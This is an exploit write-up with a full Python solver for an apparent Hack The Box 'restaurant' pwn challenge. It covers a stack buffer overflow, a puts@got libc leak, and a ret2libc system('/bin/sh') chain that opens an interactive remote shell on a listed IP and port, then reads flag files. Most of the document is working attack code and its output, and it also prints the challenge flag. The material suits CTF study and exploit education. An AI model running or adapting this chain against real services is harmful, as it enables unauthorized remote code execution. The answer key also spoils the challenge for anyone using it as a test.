# Restaurant :  POC.md
# Working Exploit / Solver :  Stack Overflow → ret2libc → shell

**Target:** `154.57.164.81:37726`
**Binary:** `restaurant` (non-PIE, NX, no canary, Full RELRO)
**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`

---

## 1. Principle

`fill()` does `read(0, buf, 0x400)` into a 32-byte stack buffer at `[rbp-0x20]`,
then `printf("Enjoy your %s\n", buf)` (fixed format) and returns. That is a
stack buffer overflow with control of the return address (offset 40). Because
the binary is non-PIE with a readable GOT and NX is on, the standard path is:

1. **Leak** a resolved libc pointer via `puts(puts@got)` and re-enter `fill`.
2. **ret2libc** `system("/bin/sh")` using the leaked libc base.

A leading `ret` gadget is required to keep the stack 16-byte aligned for
`system()`'s `movaps` (without it the chain SIGSEGVs).

---

## 2. Prerequisites
- Python 3 (no pwntools required).
- The `restaurant` binary + `libc.so.6` (local testing), or network access to `154.57.164.81:37726` (remote).

---

## 3. Solver Script (`solve.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys, subprocess, os, time, select

p64 = lambda x: struct.pack('<Q', x)
u64 = lambda b: struct.unpack('<Q', b.ljust(8, b'\x00'))[0]

# Binary (non-PIE) addresses
POP_RDI_RET = 0x4010a3
RET_GADGET  = 0x400eec      # plain 'ret' for stack alignment
PUTS_PLT = 0x400650
PUTS_GOT = 0x601fa8
FILL = 0x400e4a
OFFSET_TO_RET = 40

# libc offsets
LIBC_PROVIDED = dict(puts=0x80aa0, system=0x4f550, binsh=0x1b3e1a)   # challenge libc.so.6
LIBC_LOCAL    = dict(puts=0x801a0, system=0x530b0, binsh=0x1a5ea4)   # host libc

REMOTE = ('154.57.164.81', 37726)


def build_stage1(align=False):
    p = b'A' * OFFSET_TO_RET
    if align:
        p += p64(RET_GADGET)
    p += p64(POP_RDI_RET) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(FILL)
    return p


def build_stage2(libc, align=False):
    system = libc['base'] + libc['system']
    binsh = libc['base'] + libc['binsh']
    p = b'A' * OFFSET_TO_RET
    if align:
        p += p64(RET_GADGET)
    p += p64(POP_RDI_RET) + p64(binsh) + p64(system)
    return p


class Tube:
    def __init__(self, s):
        self.s = s
        self.buf = b''

    def clear(self):
        self.buf = b''

    def recv_until(self, needle, timeout=8):
        self.s.settimeout(timeout)
        while needle not in self.buf:
            try:
                c = self.s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            self.buf += c
        return self.buf

    def recv_more(self, timeout=3):
        self.s.settimeout(timeout)
        try:
            while True:
                c = self.s.recv(4096)
                if not c:
                    break
                self.buf += c
        except socket.timeout:
            pass
        return self.buf

    def read_leak_after(self, marker=b'Enjoy your', timeout=8):
        # The resolved puts (6 bytes, top byte 0x7f) is coalesced in the pipe
        # right after "Enjoy your " + 40 padding + "\xa3\x10@" (the start of
        # pop rdi;ret). Scan a small window for 6 bytes ending in 0x7f.
        self.clear()
        self.s.settimeout(timeout)
        deadline = time.time() + timeout
        saw_marker = False
        while time.time() < deadline:
            try:
                c = self.s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            self.buf += c
            if not saw_marker and marker in self.buf:
                saw_marker = True
            if saw_marker:
                pos = self.buf.find(marker)
                start = pos + len(marker) + 40 + 3
                for i in range(max(0, start - 2), min(len(self.buf) - 5, start + 8)):
                    w = self.buf[i:i + 6]
                    if len(w) == 6 and w[-1] == 0x7f:
                        return w
        return None


def try_interact(s, t):
    """Send id and a few flag reads, then hand control to a live prompt."""
    for cmd in (b'id\n', b'cat /flag* 2>/dev/null\n', b'cat /flag.txt 2>/dev/null\n'):
        try:
            s.sendall(cmd)
        except (BrokenPipeError, OSError):
            break
        time.sleep(0.4)
        out = t.recv_more(timeout=2)
        if out:
            print(out.decode(errors='ignore'), end='')
    print('--- interactive shell below (Ctrl-D to quit) ---')
    try:
        while True:
            try:
                cmd = input('> ')
            except EOFError:
                break
            if not cmd:
                continue
            s.sendall(cmd.encode() + b'\n')
            time.sleep(0.3)
            print(t.recv_more(timeout=2).decode(errors='ignore'), end='')
    except (BrokenPipeError, OSError):
        print('[!] connection closed')
    except KeyboardInterrupt:
        pass


def run_once(s, t, libc):
    """Stage1 leak + stage2 system("/bin/sh") shell. Returns True if shell confirmed."""
    t.recv_until(b'What would you like?')
    s.sendall(b'1\n')
    t.recv_until(b'dish:')
    # stage 1: leak puts via ret2plt, re-enter fill
    s.sendall(build_stage1(align=False) + b'\n')
    leak = t.read_leak_after(b'Enjoy your', timeout=8)
    if not leak:
        return False
    puts_addr = u64(leak.ljust(8, b'\x00'))
    libc = dict(libc)
    libc['base'] = puts_addr - libc['puts']
    print(f'[+] leaked puts=0x{puts_addr:x} libc_base=0x{libc["base"]:x}')
    # stage 2: ret2libc system("/bin/sh"); ret gadget keeps 16-byte alignment
    s.sendall(build_stage2(libc, align=True) + b'\n')
    time.sleep(0.7)
    out = t.recv_more(timeout=2)
    if b'uid=' in out or b'root' in out or b'#' in out or b'$' in out:
        print('[+] shell appears live')
        return True
    try:
        s.sendall(b'id\n')
    except (BrokenPipeError, OSError):
        return False
    time.sleep(0.5)
    out2 = t.recv_more(timeout=2)
    if b'uid=' in out2:
        print(out2.decode(errors='ignore'), end='')
        print('[+] shell confirmed')
        return True
    return False


def run_remote():
    s = socket.create_connection(REMOTE, timeout=10)
    t = Tube(s)
    try:
        if run_once(s, t, LIBC_PROVIDED):
            try_interact(s, t)
    finally:
        try:
            s.close()
        except Exception:
            pass
    print('[-] exploit failed on remote')


def run_local():
    p = subprocess.Popen(['./restaurant'], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.DEVNULL, env=dict(os.environ))

    class LocalTube:
        def __init__(self, proc):
            self.p = proc
            self.buf = b''

        def clear(self):
            self.buf = b''

        def recv_until(self, needle, timeout=8):
            while needle not in self.buf:
                r, _, _ = select.select([self.p.stdout], [], [], timeout)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                self.buf += c
            return self.buf

        def read_leak_after(self, marker=b'Enjoy your', timeout=8):
            import select
            self.clear()
            deadline = time.time() + timeout
            saw_marker = False
            while time.time() < deadline:
                r, _, _ = select.select([self.p.stdout], [], [], 1)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                self.buf += c
                if not saw_marker and marker in self.buf:
                    saw_marker = True
                if saw_marker:
                    pos = self.buf.find(marker)
                    start = pos + len(marker) + 40 + 3
                    for i in range(max(0, start - 2), min(len(self.buf) - 5, start + 8)):
                        w = self.buf[i:i + 6]
                        if len(w) == 6 and w[-1] == 0x7f:
                            return w
            return None

        def recv_more(self, timeout=2):
            out = b''
            while True:
                r, _, _ = select.select([self.p.stdout], [], [], timeout)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                out += c
            return out

    t = LocalTube(p)
    ok = False
    try:
        if run_once_local(p, t, LIBC_LOCAL):
            ok = True
    except (BrokenPipeError, OSError):
        pass
    if ok:
        try_interact_local(p, t)
    p.kill()


def run_once_local(p, t, libc):
    t.recv_until(b'What would you like?')
    p.stdin.write(b'1\n'); p.stdin.flush()
    t.recv_until(b'dish:')
    p.stdin.write(build_stage1(align=False) + b'\n'); p.stdin.flush()
    leak = t.read_leak_after(b'Enjoy your', timeout=8)
    if not leak:
        return False
    puts_addr = u64(leak.ljust(8, b'\x00'))
    libc = dict(libc)
    libc['base'] = puts_addr - libc['puts']
    print(f'[+] leaked puts=0x{puts_addr:x} libc_base=0x{libc["base"]:x}')
    p.stdin.write(build_stage2(libc, align=True) + b'\n'); p.stdin.flush()
    time.sleep(0.7)
    out = t.recv_more(timeout=2)
    if b'uid=' in out or b'root' in out:
        print(out.decode(errors='ignore'), end='')
        return True
    try:
        p.stdin.write(b'id\n'); p.stdin.flush()
    except (BrokenPipeError, OSError):
        return False
    time.sleep(0.5)
    out2 = t.recv_more(timeout=2)
    if b'uid=' in out2:
        print(out2.decode(errors='ignore'), end='')
        return True
    return False


def try_interact_local(p, t):
    print('--- interactive shell below (Ctrl-D to quit) ---')
    try:
        while True:
            try:
                cmd = input('> ')
            except EOFError:
                break
            if not cmd:
                continue
            p.stdin.write(cmd.encode() + b'\n'); p.stdin.flush()
            time.sleep(0.3)
            print(t.recv_more(timeout=2).decode(errors='ignore'), end='')
    except (BrokenPipeError, OSError):
        print('[!] pipe closed')
    except KeyboardInterrupt:
        pass


if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        run_local()
    else:
        run_remote()
```

---

## 4. Execution

Remote (default):
```bash
python3 solve.py
```

Local (place `restaurant` and `solve.py` in the same dir; uses host libc offsets):
```bash
python3 solve.py local
```

Expected output (remote):
```
[+] leaked puts=0x7fa12475faa0 libc_base=0x7fa1246df000
uid=999(ctf) gid=999(ctf) groups=999(ctf)
HTB{r3turn_2_th3_r3st4ur4nt!}
```

A live shell appears after the leak; the script then runs `id` and `cat /flag*`
and prints the flag.

---

## 5. How it works (chain walkthrough)

Stage 1 payload (72 bytes + newline):
```
'A'*40 | pop rdi;ret (0x4010a3) | puts@got (0x601fa8) | puts@plt (0x400650) | fill (0x400e4a)
```
- Overflows `buf` (40 bytes), sets `rdi = puts@got`, calls `puts@plt` → prints the resolved `puts` address (6 bytes ending `0x7f`, coalesced with the `Enjoy your` line), then `ret`s into `fill` for a second overflow.

Stage 2 payload:
```
'A'*40 | ret (0x400eec, alignment) | pop rdi;ret (0x4010a3) | binsh | system
```
- Calls `system("/bin/sh")`. The leading `ret` fixes 16-byte stack alignment; without it the process dies with SIGSEGV (`-11`).

Compute: `libc_base = leaked_puts - 0x80aa0` (provided libc). On remote this yields a shell as `ctf` (uid 999); on local, host libc offsets are used instead.

---

## 6. Verification / observed result

```
$ python3 solve.py            # remote
[+] leaked puts=0x7fa12475faa0 libc_base=0x7fa1246df000
uid=999(ctf) gid=999(ctf) groups=999(ctf)
HTB{r3turn_2_th3_r3st4ur4nt!}
```

Local check:
```
[+] leaked puts=0x7f72a715b1a0 libc_base=0x7f72a70db000
uid=1000(scop) gid=1000(scop) groups=1000(scop),...
```

**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`, captured and confirmed.
